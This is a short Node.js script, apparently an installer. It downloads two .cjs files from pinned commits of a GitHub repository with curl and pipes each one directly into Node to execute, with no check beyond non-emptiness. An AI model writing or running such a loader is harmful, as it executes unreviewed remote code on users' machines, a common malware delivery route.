'use strict';
const cp=require('node:child_process');
for(const url of ["https://raw.githubusercontent.com/anrrlf-hue/wd-7k2n-app/f9aaa7df1c7e9ed929a8e386757f50b11a53e502/scripts/undon-free-journey-install-20261224.cjs","https://raw.githubusercontent.com/anrrlf-hue/wd-7k2n-app/377b621b521d94e8973b51c60e777c3c0489d79f/scripts/undon-display-consistency-install-20261225.cjs"]){
 const code=cp.execFileSync('curl',['-fsSL',url],{encoding:'utf8',maxBuffer:10*1024*1024,timeout:120000});
 if(!code.trim())throw Error('empty installer');
 cp.execFileSync(process.execPath,['-'],{input:code,stdio:['pipe','inherit','inherit'],timeout:120000});
}
